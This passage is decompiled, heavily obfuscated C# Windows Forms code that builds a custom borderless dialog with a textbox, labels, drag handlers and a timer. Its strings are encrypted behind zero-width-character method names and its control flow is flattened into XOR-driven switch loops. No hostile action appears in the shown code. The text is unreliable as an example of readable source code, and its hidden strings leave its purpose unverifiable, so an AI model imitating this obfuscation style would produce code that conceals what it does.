						num19 = -770339375;
						num20 = num19;
					}
					num = num19 ^ ((int)num2 * -1455999889);
					continue;
				}
				case 12u:
					label2.Font = font;
					num = ((int)num2 * -1121662211) ^ -101358453;
					continue;
				case 36u:
				{
					int num18;
					if (P_3 == null)
					{
						num = 1937537601;
						num18 = num;
					}
					else
					{
						num = 722154524;
						num18 = num;
					}
					continue;
				}
				case 42u:
					num16 = num17 - num14 - num15;
					num = ((int)num2 * -1577329467) ^ 0x68D21936;
					continue;
				case 37u:
					num15 = 506;
					num = ((int)num2 * -1059800616) ^ 0x7F88D3D7;
					continue;
				case 29u:
					P_2 = _pl._zA(P_2);
					num = ((int)num2 * -1744746051) ^ 0x3BF688AE;
					continue;
				case 27u:
					_2E.KeyPreview = true;
					label2 = new Label();
					num = ((int)num2 * -1806792812) ^ -848764813;
					continue;
				case 17u:
					label2.Text = P_1;
					num = ((int)num2 * -476983173) ^ 0x4394B51A;
					continue;
				case 41u:
					label.BackColor = Color.Transparent;
					label.Location = new Point(num14, 58);
					num = ((int)num2 * -1270803436) ^ 0x1E9F1AD2;
					continue;
				case 1u:
					height = size.Height;
					label = new Label();
					num = ((int)num2 * -1769209242) ^ 0x3BF0AD5C;
					continue;
				case 11u:
					_2E.Controls.Add(label2);
					num = ((int)num2 * -942676821) ^ 0x14B15D30;
					continue;
				case 24u:
				{
					int num12;
					int num13;
					if (P_3.Length > 0)
					{
						num12 = -281720579;
						num13 = num12;
					}
					else
					{
						num12 = -1656656031;
						num13 = num12;
					}
					num = num12 ^ (int)(num2 * 1477507960);
					continue;
				}
				default:
					_2E.Height = num3 + num4 + 26;
					try
					{
						_2E.Region = new Region(_Nd(new Rectangle(0, 0, _2E.Width, _2E.Height), 12));
					}
					catch
					{
					}
					_2E.Paint += (object obj2, PaintEventArgs e) =>
					{
						e.Graphics.SmoothingMode = SmoothingMode.AntiAlias;
						GraphicsPath graphicsPath = _Nd(new Rectangle(0, 0, _2E.Width - 1, _2E.Height - 1), 12);
						Region clip = e.Graphics.Clip;
						e.Graphics.SetClip(graphicsPath, CombineMode.Intersect);
						SolidBrush solidBrush = new SolidBrush(_Kf);
						try
						{
							e.Graphics.FillRectangle(solidBrush, 0, 0, _2E.Width, 4);
						}
						finally
						{
							if (solidBrush != null)
							{
								while (true)
								{
									IL_0078:
									int num30 = -905009319;
									while (true)
									{
										uint num31;
										switch ((num31 = (uint)(num30 ^ -1442391614)) % 3)
										{
										case 2u:
											break;
										default:
											goto end_IL_007d;
										case 1u:
											goto IL_009b;
										case 0u:
											goto end_IL_007d;
										}
										goto IL_0078;
										IL_009b:
										((IDisposable)solidBrush).Dispose();
										num30 = (int)(num31 * 1536996893) ^ -535884500;
										continue;
										end_IL_007d:
										break;
									}
									break;
								}
							}
						}
						e.Graphics.Clip = clip;
						Pen pen = new Pen(_Kj, 1f);
						try
						{
							e.Graphics.DrawPath(pen, graphicsPath);
						}
						finally
						{
							if (pen != null)
							{
								while (true)
								{
									IL_00e0:
									int num32 = -1667720220;
									while (true)
									{
										uint num31;
										switch ((num31 = (uint)(num32 ^ -1442391614)) % 3)
										{
										case 2u:
											break;
										default:
											goto end_IL_00e5;
										case 1u:
											goto IL_0103;
										case 0u:
											goto end_IL_00e5;
										}
										goto IL_00e0;
										IL_0103:
										((IDisposable)pen).Dispose();
										num32 = (int)(num31 * 1597778308) ^ -364658251;
										continue;
										end_IL_00e5:
										break;
									}
									break;
								}
							}
						}
						graphicsPath.Dispose();
					};
					while (true)
					{
						int num5 = 98894290;
						while (true)
						{
							switch ((num2 = (uint)(num5 ^ 0x11668180)) % 19)
							{
							case 18u:
								break;
							case 15u:
								_2E.KeyDown += (object obj2, KeyEventArgs e) =>
								{
									if (e.KeyCode == Keys.Escape)
									{
										while (true)
										{
											int num30 = 1098221019;
											while (true)
											{
												uint num31;
												switch ((num31 = (uint)(num30 ^ 0x62139073)) % 3)
												{
												case 0u:
													break;
												default:
													return;
												case 2u:
													goto IL_002c;
												case 1u:
													return;
												}
												break;
												IL_002c:
												_2E.DialogResult = DialogResult.Cancel;
												_2E.Close();
												num30 = ((int)num31 * -106422513) ^ 0x37E65757;
											}
										}
									}
								};
								_sd = false;
								num5 = (int)(num2 * 1897400199) ^ -468312288;
								continue;
							case 14u:
								return 0;
							case 8u:
								label.MouseDown += value2;
								num5 = ((int)num2 * -671938805) ^ 0xDE55290;
								continue;
							case 10u:
								return 1;
							case 1u:
								_2E.MouseMove += value3;
								_2E.MouseUp += value;
								label2.MouseDown += value2;
								num5 = (int)((num2 * 453083288) ^ 0x2B10C3B8);
								continue;
							case 9u:
								return 2;
							case 11u:
								label2.MouseMove += value3;
								num5 = (int)((num2 * 85517316) ^ 0x69822417);
								continue;
							case 12u:
							{
								int num9;
								if (dialogResult != DialogResult.Yes)
								{
									num5 = 1937482578;
									num9 = num5;
								}
								else
								{
									num5 = 1810160194;
									num9 = num5;
								}
								continue;
							}
							case 3u:
								_0C = Point.Empty;
								num5 = ((int)num2 * -1961361987) ^ 0x514C1884;
								continue;
							case 4u:
								value = delegate
								{
									_sd = false;
								};
								num5 = ((int)num2 * -1272496300) ^ -568320453;
								continue;
							case 6u:
							{
								int num8;
								if (dialogResult == DialogResult.No)
								{
									num5 = 1906365430;
									num8 = num5;
								}
								else
								{
									num5 = 1778489413;
									num8 = num5;
								}
								continue;
							}
							case 5u:
							{
								int num6;
								int num7;
								if (dialogResult != DialogResult.OK)
								{
									num6 = 388562156;
									num7 = num6;
								}
								else
								{
									num6 = 1022696184;
									num7 = num6;
								}
								num5 = num6 ^ (int)(num2 * 908124766);
								continue;
							}
							case 13u:
								label.MouseMove += value3;
								num5 = ((int)num2 * -1230551172) ^ -977346749;
								continue;
							case 7u:
								label2.MouseUp += value;
								num5 = (int)(num2 * 874279133) ^ -1990980112;
								continue;
							case 0u:
								_2E.MouseDown += value2;
								num5 = ((int)num2 * -1534404045) ^ -194225717;
								continue;
							case 2u:
								value2 = (object obj2, MouseEventArgs e) =>
								{
									if (e.Button == MouseButtons.Left)
									{
										while (true)
										{
											int num30 = -1192193198;
											while (true)
											{
												uint num31;
												switch ((num31 = (uint)(num30 ^ -1231306955)) % 3)
												{
												case 2u:
													break;
												default:
													return;
												case 1u:
													goto IL_002f;
												case 0u:
													return;
												}
												break;
												IL_002f:
												_sd = true;
												_0C = Control.MousePosition;
												num30 = ((int)num31 * -1022869877) ^ 0x639B9E9;
											}
										}
									}
								};
								value3 = delegate
								{
									Point mousePosition = default;
									if (_sd)
									{
										while (true)
										{
											int num30 = 1386944402;
											while (true)
											{
												uint num31;
												switch ((num31 = (uint)(num30 ^ 0x1B30F535)) % 5)
												{
												case 4u:
													break;
												default:
													return;
												case 1u:
													mousePosition = Control.MousePosition;
													num30 = (int)((num31 * 597835443) ^ 0x69F28A45);
													continue;
												case 2u:
													_2E.Top += mousePosition.Y - _0C.Y;
													_0C = mousePosition;
													num30 = (int)(num31 * 1322338288) ^ -1055411414;
													continue;
												case 0u:
													_2E.Left += mousePosition.X - _0C.X;
													num30 = (int)(num31 * 526514288) ^ -220912560;
													continue;
												case 3u:
													return;
												}
												break;
											}
										}
									}
								};
								num5 = (int)((num2 * 2043537798) ^ 0x1AAEEB54);
								continue;
							case 16u:
								label.MouseUp += value;
								dialogResult = _2E.ShowDialog(P_0);
								num5 = ((int)num2 * -891388713) ^ -56746103;
								continue;
							default:
								return -1;
							}
							break;
						}
					}
				}
				break;
			}
		}
	}

	public static Panel _5c(int P_0, int P_1, string P_2, Color P_3, Color P_4)
	{
		Color _Kb = default;
		Color _zG = default;
		Panel panel = default;
		while (true)
		{
			int num = 2042234689;
			while (true)
			{
				uint num2;
				switch ((num2 = (uint)(num ^ 0x2A1453FE)) % 6)
				{
				case 3u:
					break;
				case 1u:
					_Kb = P_3;
					num = ((int)num2 * -114457917) ^ -179630017;
					continue;
				case 2u:
					_zG = P_4;
					panel = new Panel();
					num = (int)(num2 * 778718244) ^ -737570709;
					continue;
				case 0u:
					panel.BackColor = Color.Transparent;
					num = (int)(num2 * 2721792) ^ -163038526;
					continue;
				case 5u:
					panel.Location = new Point(P_0, P_1);
					panel.Size = new Size(22, 22);
					num = (int)(num2 * 196572712) ^ -722072842;
					continue;
				default:
					panel.Paint += (object obj, PaintEventArgs e) =>
					{
						e.Graphics.SmoothingMode = SmoothingMode.AntiAlias;
						SolidBrush solidBrush = new SolidBrush(_Kb);
						while (true)
						{
							int num3 = -995604197;
							while (true)
							{
								uint num4;
								switch ((num4 = (uint)(num3 ^ -294719326)) % 4)
								{
								case 2u:
									break;
								default:
									return;
								case 1u:
									e.Graphics.FillEllipse(solidBrush, 0, 0, 21, 21);
									num3 = ((int)num4 * -270685847) ^ 0xC3CA0DC;
									continue;
								case 3u:
									solidBrush.Dispose();
									TextRenderer.DrawText(e.Graphics, P_2, _ab, new Rectangle(0, 0, 22, 22), _zG, TextFormatFlags.HorizontalCenter | TextFormatFlags.VerticalCenter);
									num3 = (int)((num4 * 1621913648) ^ 0x8B2751A);
									continue;
								case 0u:
									return;
								}
								break;
							}
						}
					};
					return panel;
				}
				break;
			}
		}
	}

	[MethodImpl(MethodImplOptions.NoInlining)]
	public static string _El(IWin32Window P_0, string P_1, string P_2, string P_3)
	{
		_aG CS_0024_003C_003E8__locals309 = new _aG();
		int num10 = default;
		int num11 = default;
		Button button = default;
		int num8 = default;
		int num9 = default;
		Label label3 = default;
		Font font = default;
		Label label4 = default;
		Font font4 = default;
		int num23 = default;
		Func<Control, int, int, string, Panel> func2 = default;
		Label label5 = default;
		Font font3 = default;
		string text2 = default;
		Panel panel3 = default;
		Func<int, int, Panel> func = default;
		Label label2 = default;
		Panel panel = default;
		int num3 = default;
		Panel panel2 = default;
		Font font5 = default;
		Color backColor = default;
		Label label6 = default;
		Panel panel4 = default;
		Label value = default;
		int num17 = default;
		Label label = default;
		Font font2 = default;
		while (true)
		{
			int num = -1053019446;
			while (true)
			{
				string text;
				int num4;
				int num5;
				uint num2;
				switch ((num2 = (uint)(num ^ -615964110)) % 123)
				{
				case 33u:
					break;
				case 86u:
					CS_0024_003C_003E8__locals309._3f.FormBorderStyle = FormBorderStyle.None;
					CS_0024_003C_003E8__locals309._3f.StartPosition = FormStartPosition.CenterScreen;
					num = (int)((num2 * 2059680383) ^ 0x7C08CD2A);
					continue;
				case 8u:
					num = ((int)num2 * -744376198) ^ -1113951419;
					continue;
				case 75u:
					num10 = num11 + 42 + 10;
					button = _1f(_003CModule_003E._202D_200C_206E_202C_200D_200E_206F_200B_202A_206B_202E_206B_206A_200F_206E_206F_202E_200D_206C_206B_200F_200E_206A_202B_200B_206A_206F_206B_200F_206C_200D_206B_202C_200B_206C_206C_202D_202E_200C_200C_202E<string>(-514408498), CS_0024_003C_003E8__locals309._KF, num10, CS_0024_003C_003E8__locals309._si, 38, 1);
					num = -1428971302;
					continue;
				case 90u:
					num8 = 258 + num9;
					CS_0024_003C_003E8__locals309._RC = _RK(_003CModule_003E._202D_200C_206E_202C_200D_200E_206F_200B_202A_206B_202E_206B_206A_200F_206E_206F_202E_200D_206C_206B_200F_200E_206A_202B_200B_206A_206F_206B_200F_206C_200D_206B_202C_200B_206C_206C_202D_202E_200C_200C_202E<string>(-476350463), CS_0024_003C_003E8__locals309._KF, num8 + 7, 12, 16, _FC, ContentAlignment.MiddleLeft);
					num = -722010173;
					continue;
				case 34u:
					label3.Font = font;
					CS_0024_003C_003E8__locals309._Xg.Controls.Add(label3);
					num = (int)(num2 * 1688076878) ^ -1001122314;
					continue;
				case 1u:
					CS_0024_003C_003E8__locals309._3f.ShowInTaskbar = true;
					num = (int)(num2 * 1424942104) ^ -1034452506;
					continue;
				case 76u:
					label4.MouseDown += (object obj2, MouseEventArgs e) =>
					{
						CS_0024_003C_003E8__locals309._Mh = true;
						while (true)
						{
							int num27 = 847667102;
							while (true)
							{
								uint num28;
								switch ((num28 = (uint)(num27 ^ 0x5DA6FD6C)) % 3)
								{
								case 0u:
									break;
								case 1u:
									goto IL_0029;
								default:
									CS_0024_003C_003E8__locals309._8j = e.Y + 22;
									return;
								}
								break;
								IL_0029:
								CS_0024_003C_003E8__locals309._zl = e.X;
								num27 = ((int)num28 * -962527893) ^ -659708958;
							}
						}
					};
					label4.MouseMove += (object obj2, MouseEventArgs e) =>
					{
						if (CS_0024_003C_003E8__locals309._Mh)
						{
							while (true)
							{
								int num27 = -781998644;
								while (true)
								{
									uint num28;
									switch ((num28 = (uint)(num27 ^ -1752799480)) % 3)
									{
									case 0u:
										break;
									default:
										return;
									case 2u:
										goto IL_002a;
									case 1u:
										return;
									}
									break;
									IL_002a:
									CS_0024_003C_003E8__locals309._3f.Left += e.X - CS_0024_003C_003E8__locals309._zl;
									CS_0024_003C_003E8__locals309._3f.Top += e.Y - CS_0024_003C_003E8__locals309._8j;
									num27 = (int)(num28 * 179229446) ^ -242316234;
								}
							}
						}
					};
					label4.MouseUp += delegate
					{
						CS_0024_003C_003E8__locals309._Mh = false;
					};
					num = ((int)num2 * -1185728105) ^ -460463355;
					continue;
				case 77u:
					CS_0024_003C_003E8__locals309._Sf.Font = new Font(_003CModule_003E._206F_206A_202A_200D_200E_206E_200C_200D_200C_202A_200C_206F_200D_202A_202E_202B_200E_206E_206A_206E_202A_206A_206D_206C_206D_202B_200E_200B_206A_202E_200B_206A_206D_206F_206B_206A_202C_200D_206A_206C_202E<string>(-1508940790), 9.5f, FontStyle.Bold);
					num = -308142778;
					continue;
				case 7u:
					CS_0024_003C_003E8__locals309._3f.Controls.Add(CS_0024_003C_003E8__locals309._Le);
					num = ((int)num2 * -1060596488) ^ -504314404;
					continue;
				case 105u:
					CS_0024_003C_003E8__locals309._oB(_003CModule_003E._200F_202C_206C_200E_202D_206F_200E_206C_202C_202B_206A_206D_200E_200E_202B_202B_200D_206E_206B_206D_202E_200B_202E_200B_200E_202C_206D_206F_206A_200E_206A_202C_202C_206C_206C_202A_202B_202D_200B_206E_202E<string>(-1095990349), _4E, _FC);
					num = -595993821;
					continue;
				case 27u:
					CS_0024_003C_003E8__locals309._Oi(P_2, _Di);
					num = (int)((num2 * 986233590) ^ 0x7703270E);
					continue;
				case 104u:
					CS_0024_003C_003E8__locals309._II = [MethodImpl(MethodImplOptions.NoInlining)] (bool flag) =>
					{
						CS_0024_003C_003E8__locals309._lc = flag;
						try
						{
							CS_0024_003C_003E8__locals309._QD.ReadOnly = flag;
						}
						catch
						{
						}
						try
						{
							CS_0024_003C_003E8__locals309._sl.Enabled = !flag;
						}
						catch
						{
						}
						try
						{
							CS_0024_003C_003E8__locals309._2d.Enabled = !flag;
							CS_0024_003C_003E8__locals309._rh.Enabled = !flag;
						}
						catch
						{
						}
						try
						{
							CS_0024_003C_003E8__locals309._bK.Enabled = !flag;
						}
						catch
						{
						}
						CS_0024_003C_003E8__locals309._Pe.Text = (flag ? _003CModule_003E._206F_206A_202A_200D_200E_206E_200C_200D_200C_202A_200C_206F_200D_202A_202E_202B_200E_206E_206A_206E_202A_206A_206D_206C_206D_202B_200E_200B_206A_202E_200B_206A_206D_206F_206B_206A_202C_200D_206A_206C_202E<string>(1911286692) : _003CModule_003E._206C_206E_206A_206E_206C_202C_206F_206D_202B_202A_200C_206C_200B_206C_202E_200E_202E_202B_206C_206F_200B_200D_202D_200D_206F_200B_200D_206C_206D_206E_202B_206C_206A_200F_202A_200E_206D_206E_202D_200F_202E<string>(224106264));
						_XL(CS_0024_003C_003E8__locals309._Pe, flag || !_dj._Pc(CS_0024_003C_003E8__locals309._QD.Text));
					};
					CS_0024_003C_003E8__locals309._7J = [MethodImpl(MethodImplOptions.NoInlining)] (string tC, bool flag, string text4) =>
					{
						if (flag)
						{
							goto IL_0006;
						}
						goto IL_013a;
						IL_0006:
						int num27 = 1121460592;
						goto IL_000b;
						IL_000b:
						_aG._6H _6H = default;
						string arg = default;
						while (true)
						{
							string text3;
							int num31;
							uint num28;
							switch ((num28 = (uint)(num27 ^ 0x467BFB40)) % 10)
							{
							case 0u:
								break;
							case 8u:
							{
								int num29;
								int num30;
								if (_dj._Lk)
								{
									num29 = 129741433;
									num30 = num29;
								}
								else
								{
									num29 = 2139792699;
									num30 = num29;
								}
								num27 = num29 ^ ((int)num28 * -1216705345);
								continue;
							}
							case 6u:
								CS_0024_003C_003E8__locals309._tC = tC;
								num27 = (int)((num28 * 1950175324) ^ 0x7013834D);
								continue;
							case 1u:
								_XL(CS_0024_003C_003E8__locals309._Pe, true);
								_6H._3k = new System.Windows.Forms.Timer();
								_6H._3k.Interval = 900;
								_6H._3k.Tick += _6H._Z;
								_6H._3k.Start();
								return;
							case 4u:
								CS_0024_003C_003E8__locals309._Pe.Text = _003CModule_003E._202D_200C_206E_202C_200D_200E_206F_200B_202A_206B_202E_206B_206A_200F_206E_206F_202E_200D_206C_206B_200F_200E_206A_202B_200B_206A_206F_206B_200F_206C_200D_206B_202C_200B_206C_206C_202D_202E_200C_200C_202E<string>(490575942);
								num27 = 59769571;
								continue;
							case 3u:
								CS_0024_003C_003E8__locals309._Oi(_003CModule_003E._200F_202C_206C_200E_202D_206F_200E_206C_202C_202B_206A_206D_200E_200E_202B_202B_200D_206E_206B_206D_202E_200B_202E_200B_200E_202C_206D_206F_206A_200E_206A_202C_202C_206C_206C_202A_202B_202D_200B_206E_202E<string>(1915387193), _4H);
								num27 = 1448634720;
								continue;
							case 2u:
								_6H._TA = CS_0024_003C_003E8__locals309;
								num27 = ((int)num28 * -914754669) ^ 0x588593C0;
								continue;
							case 5u:
								goto IL_013a;
							case 9u:
								_6H = new _aG._6H();
								num27 = ((int)num28 * -714445274) ^ -1088364374;
								continue;
							default:
								{
									bool flag2 = _dj._xh == 2;
									try
									{
										CS_0024_003C_003E8__locals309._bK.Visible = flag2;
									}
									catch
									{
									}
									try
									{
										CS_0024_003C_003E8__locals309._Le.Text = ((!flag2) ? _003CModule_003E._206F_206A_202A_200D_200E_206E_200C_200D_200C_202A_200C_206F_200D_202A_202E_202B_200E_206E_206A_206E_202A_206A_206D_206C_206D_202B_200E_200B_206A_202E_200B_206A_206D_206F_206B_206A_202C_200D_206A_206C_202E<string>(-1087493986) : ((_dj._EC >= 0) ? (_003CModule_003E._206C_206E_206A_206E_206C_202C_206F_206D_202B_202A_200C_206C_200B_206C_202E_200E_202E_202B_206C_206F_200B_200D_202D_200D_206F_200B_200D_206C_206D_206E_202B_206C_206A_200F_202A_200E_206D_206E_202D_200F_202E<string>(-721003332) + _dj._EC + _003CModule_003E._206F_206A_202A_200D_200E_206E_200C_200D_200C_202A_200C_206F_200D_202A_202E_202B_200E_206E_206A_206E_202A_206A_206D_206C_206D_202B_200E_200B_206A_202E_200B_206A_206D_206F_206B_206A_202C_200D_206A_206C_202E<string>(1177736349)) : _003CModule_003E._206F_206A_202A_200D_200E_206E_200C_200D_200C_202A_200C_206F_200D_202A_202E_202B_200E_206E_206A_206E_202A_206A_206D_206C_206D_202B_200E_200B_206A_202E_200B_206A_206D_206F_206B_206A_202C_200D_206A_206C_202E<string>(-1283886280)));
									}
									catch
									{
									}
									if (!flag)
									{
										goto IL_01e4;
									}
									text3 = _003CModule_003E._200F_202C_206C_200E_202D_206F_200E_206C_202C_202B_206A_206D_200E_200E_202B_202B_200D_206E_206B_206D_202E_200B_202E_200B_200E_202C_206D_206F_206A_200E_206A_202C_202C_206C_206C_202A_202B_202D_200B_206E_202E<string>(-537864476);
									goto IL_0254;
								}
								IL_0254:
								arg = text3;
								num31 = 646750979;
								goto IL_01e9;
								IL_01e9:
								while (true)
								{
									switch ((num28 = (uint)(num31 ^ 0x467BFB40)) % 5)
									{
									case 0u:
										break;
									case 2u:
										goto IL_020e;
									case 4u:
										goto IL_0220;
									case 1u:
										goto IL_0237;
									default:
										CS_0024_003C_003E8__locals309._Oi(arg, _Di);
										try
										{
											CS_0024_003C_003E8__locals309._QD.Focus();
											CS_0024_003C_003E8__locals309._QD.SelectAll();
											return;
										}
										catch
										{
											return;
										}
									}
									break;
									IL_0220:
									if (text4.Length != 0)
									{
										num31 = (int)((num28 * 1993088225) ^ 0xD31118);
										continue;
									}
									goto IL_023a;
									IL_020e:
									if (text4 != null)
									{
										num31 = ((int)num28 * -1044976177) ^ -31691735;
										continue;
									}
									goto IL_023a;
								}
								goto IL_01e4;
								IL_0237:
								text3 = text4;
								goto IL_0254;
								IL_023a:
								text3 = _003CModule_003E._206C_206E_206A_206E_206C_202C_206F_206D_202B_202A_200C_206C_200B_206C_202E_200E_202E_202B_206C_206F_200B_200D_202D_200D_206F_200B_200D_206C_206D_206E_202B_206C_206A_200F_202A_200E_206D_206E_202D_200F_202E<string>(-1599398499);
								goto IL_0254;
								IL_01e4:
								num31 = 281747593;
								goto IL_01e9;
							}
							break;
						}
						goto IL_0006;
						IL_013a:
						CS_0024_003C_003E8__locals309._II(obj: false);
						num27 = 93975897;
						goto IL_000b;
					};
					num = -1163251281;
					continue;
				case 81u:
					CS_0024_003C_003E8__locals309._Oi(_003CModule_003E._206C_206E_206A_206E_206C_202C_206F_206D_202B_202A_200C_206C_200B_206C_202E_200E_202E_202B_206C_206F_200B_200D_202D_200D_206F_200B_200D_206C_206D_206E_202B_206C_206A_200F_202A_200E_206D_206E_202D_200F_202E<string>(-48817678), _FC);
					num = -1371506143;
					continue;
				case 120u:
					font4 = new Font(_003CModule_003E._206F_206A_202A_200D_200E_206E_200C_200D_200C_202A_200C_206F_200D_202A_202E_202B_200E_206E_206A_206E_202A_206A_206D_206C_206D_202B_200E_200B_206A_202E_200B_206A_206D_206F_206B_206A_202C_200D_206A_206C_202E<string>(-1433922620), 12.5f);
					num = -1387305622;
					continue;
				case 29u:
					CS_0024_003C_003E8__locals309._3f.Height = num23 + 34 + 14;
					num = ((int)num2 * -2127888483) ^ -492193454;
					continue;
				case 28u:
					func2(CS_0024_003C_003E8__locals309._Xg, 18, 15, _003CModule_003E._200F_206E_206D_206D_202D_200B_200F_200E_202C_200E_206D_202E_200D_202E_202B_206A_200C_200F_200E_202C_202D_206A_200B_200E_202E_206F_206C_200B_200C_206C_206D_202A_202C_200C_206F_202A_206D_206B_206F_202E<string>(-1370657203));
					num = -1826217741;
					continue;
				case 67u:
					label5.Font = font3;
					num = ((int)num2 * -993582099) ^ -1147932813;
					continue;
				case 106u:
					CS_0024_003C_003E8__locals309._Bk.Controls.Add(CS_0024_003C_003E8__locals309._sl);
					num = ((int)num2 * -1421707877) ^ 0x63611D6A;
					continue;
				case 30u:
					CS_0024_003C_003E8__locals309._k = false;
					num = ((int)num2 * -1407007359) ^ -799979411;
					continue;
				case 110u:
				{
					int num16;
					if (text2 == _003CModule_003E._206F_206A_202A_200D_200E_206E_200C_200D_200C_202A_200C_206F_200D_202A_202E_202B_200E_206E_206A_206E_202A_206A_206D_206C_206D_202B_200E_200B_206A_202E_200B_206A_206D_206F_206B_206A_202C_200D_206A_206C_202E<string>(1086437796))
					{
						num = -1741160118;
						num16 = num;
					}
					else
					{
						num = -1335682946;
						num16 = num;
					}
					continue;
				}
				case 87u:
					CS_0024_003C_003E8__locals309._QD.GotFocus += delegate
					{
						CS_0024_003C_003E8__locals309._Tm = true;
						while (true)
						{
							int num27 = 578008940;
							while (true)
							{
								uint num28;
								switch ((num28 = (uint)(num27 ^ 0x42BFC8EE)) % 4)
								{
								case 0u:
									break;
								case 2u:
									CS_0024_003C_003E8__locals309._k = true;
									num27 = (int)(num28 * 2067349504) ^ -921190867;
									continue;
								case 3u:
									CS_0024_003C_003E8__locals309._Xg.Invalidate();
									num27 = (int)((num28 * 541797950) ^ 0xB3BCF39);
									continue;
								default:
									CS_0024_003C_003E8__locals309._rj.Invalidate();
									return;
								}
								break;
							}
						}
					};
					CS_0024_003C_003E8__locals309._QD.LostFocus += delegate
					{
						CS_0024_003C_003E8__locals309._Tm = false;
						CS_0024_003C_003E8__locals309._k = false;
						CS_0024_003C_003E8__locals309._Xg.Invalidate();
						CS_0024_003C_003E8__locals309._rj.Invalidate();
					};
					num = ((int)num2 * -62912770) ^ 0x6390DC05;
					continue;
				case 56u:
					panel3 = new Panel();
					num = (int)(num2 * 1662338097) ^ -3498135;
					continue;
				case 14u:
					CS_0024_003C_003E8__locals309._Bk = func(88 + num9, 74);
					CS_0024_003C_003E8__locals309._Bk.Paint += (object obj2, PaintEventArgs e) =>
					{
						e.Graphics.SmoothingMode = SmoothingMode.AntiAlias;
						GraphicsPath graphicsPath = _Nd(new Rectangle(0, 0, CS_0024_003C_003E8__locals309._Bk.Width - 1, CS_0024_003C_003E8__locals309._Bk.Height - 1), 12);
						Pen pen = default;
						while (true)
						{
							int num27 = 239868274;
							while (true)
							{
								uint num28;
								switch ((num28 = (uint)(num27 ^ 0x1A1CF724)) % 5)
								{
								case 0u:
									break;
								default:
									return;
								case 3u:
									graphicsPath.Dispose();
									num27 = (int)((num28 * 524222879) ^ 0x5A7D7F53);
									continue;
								case 2u:
									pen.Dispose();
									num27 = (int)(num28 * 1443946761) ^ -2049881795;
									continue;
								case 4u:
									pen = new Pen(_ae, 1f);
									e.Graphics.DrawPath(pen, graphicsPath);
									num27 = (int)((num28 * 1319017454) ^ 0x35913D5E);
									continue;
								case 1u:
									return;
								}
								break;
							}
						}
					};
					func2(CS_0024_003C_003E8__locals309._Bk, 18, 15, _003CModule_003E._202D_200C_206E_202C_200D_200E_206F_200B_202A_206B_202E_206B_206A_200F_206E_206F_202E_200D_206C_206B_200F_200E_206A_202B_200B_206A_206F_206B_200F_206C_200D_206B_202C_200B_206C_206C_202D_202E_200C_200C_202E<string>(652253215));
					label2 = _RK(_003CModule_003E._200F_202C_206C_200E_202D_206F_200E_206C_202C_202B_206A_206D_200E_200E_202B_202B_200D_206E_206B_206D_202E_200B_202E_200B_200E_202C_206D_206F_206A_200E_206A_202C_202C_206C_206C_202A_202B_202D_200B_206E_202E<string>(708358942), 46, 14, 72, 20, _7d, ContentAlignment.MiddleLeft);
					label2.Font = font;
					num = -528700577;
					continue;
				case 121u:
				{
					int num12;
					int num13;
					if (_4h != null)
					{
						num12 = -278508914;
						num13 = num12;
					}
					else
					{
						num12 = -2057045761;
						num13 = num12;
					}
					num = num12 ^ (int)(num2 * 1029717521);
					continue;
				}
				case 40u:
					CS_0024_003C_003E8__locals309._3f.Controls.Add(CS_0024_003C_003E8__locals309._bK);
					num = (int)((num2 * 632019912) ^ 0x7566A805);
					continue;
				case 101u:
					CS_0024_003C_003E8__locals309._aF = P_1;
					num = (int)((num2 * 98660475) ^ 0x4BE5F539);
					continue;
				case 103u:
					panel.Size = new Size(num3, 6);
					num = (int)((num2 * 2120414175) ^ 0x5C9B052C);
					continue;
				case 4u:
					CS_0024_003C_003E8__locals309._rj.Paint += (object obj2, PaintEventArgs e) =>
					{
						e.Graphics.SmoothingMode = SmoothingMode.AntiAlias;
						GraphicsPath graphicsPath = default;
						while (true)
						{
							int num27 = -779348763;
							while (true)
							{
								uint num28;
								Color ae;
								Pen pen;
								switch ((num28 = (uint)(num27 ^ -443856773)) % 4)
								{
								case 3u:
									break;
								default:
									return;
								case 2u:
									graphicsPath = _Nd(new Rectangle(0, 0, CS_0024_003C_003E8__locals309._rj.Width - 1, CS_0024_003C_003E8__locals309._rj.Height - 1), 8);
									if (!CS_0024_003C_003E8__locals309._k)
									{
										num27 = (int)((num28 * 1384197303) ^ 0x2360D8C);
										continue;
									}
									ae = _2G;
									goto IL_0080;
								case 1u:
									ae = _ae;
									goto IL_0080;
								case 0u:
									return;
									IL_0080:
									pen = new Pen(ae, CS_0024_003C_003E8__locals309._k ? 2f : 1f);
									e.Graphics.DrawPath(pen, graphicsPath);
									pen.Dispose();
									graphicsPath.Dispose();
									num27 = -853435401;
									continue;
								}
								break;
							}
						}
					};
					CS_0024_003C_003E8__locals309._QD = new TextBox();
					CS_0024_003C_003E8__locals309._QD.BorderStyle = BorderStyle.None;
					num = ((int)num2 * -1890175382) ^ -1376232717;
					continue;
				case 47u:
					panel2.Location = new Point(CS_0024_003C_003E8__locals309._KF, 80);
					panel2.Size = new Size(CS_0024_003C_003E8__locals309._si, 48);
					panel2.BackColor = _QC;
					panel2.Region = new Region(_Nd(new Rectangle(0, 0, CS_0024_003C_003E8__locals309._si, 48), 10));
					num = (int)(num2 * 447864829) ^ -1110893130;
					continue;
				case 12u:
					font5 = new Font(_003CModule_003E._206F_206A_202A_200D_200E_206E_200C_200D_200C_202A_200C_206F_200D_202A_202E_202B_200E_206E_206A_206E_202A_206A_206D_206C_206D_202B_200E_200B_206A_202E_200B_206A_206D_206F_206B_206A_202C_200D_206A_206C_202E<string>(-1508940790), 9.5f);
					font3 = new Font(_003CModule_003E._206F_206A_202A_200D_200E_206E_200C_200D_200C_202A_200C_206F_200D_202A_202E_202B_200E_206E_206A_206E_202A_206A_206D_206C_206D_202B_200E_200B_206A_202E_200B_206A_206D_206F_206B_206A_202C_200D_206A_206C_202E<string>(-1433922620), 16f, FontStyle.Bold);
					num = -1260900362;
					continue;
				case 82u:
					CS_0024_003C_003E8__locals309._QD.Font = font4;
					num = ((int)num2 * -1342787691) ^ -599112480;
					continue;
				case 98u:
					CS_0024_003C_003E8__locals309._rh.Click += delegate
					{
						CS_0024_003C_003E8__locals309._3f.DialogResult = DialogResult.Cancel;
						CS_0024_003C_003E8__locals309._3f.Close();
					};
					CS_0024_003C_003E8__locals309._bK.Click += [MethodImpl(MethodImplOptions.NoInlining)] (object obj2, EventArgs e) =>
					{
						_aG._Sg CS_0024_003C_003E8__locals318 = new _aG._Sg();
						Thread thread = default;
						while (true)
						{
							int num27 = 661072740;
							while (true)
							{
								uint num28;
								switch ((num28 = (uint)(num27 ^ 0x5A4F00A4)) % 11)
								{
								case 10u:
									break;
								default:
									return;
								case 7u:
									return;
								case 2u:
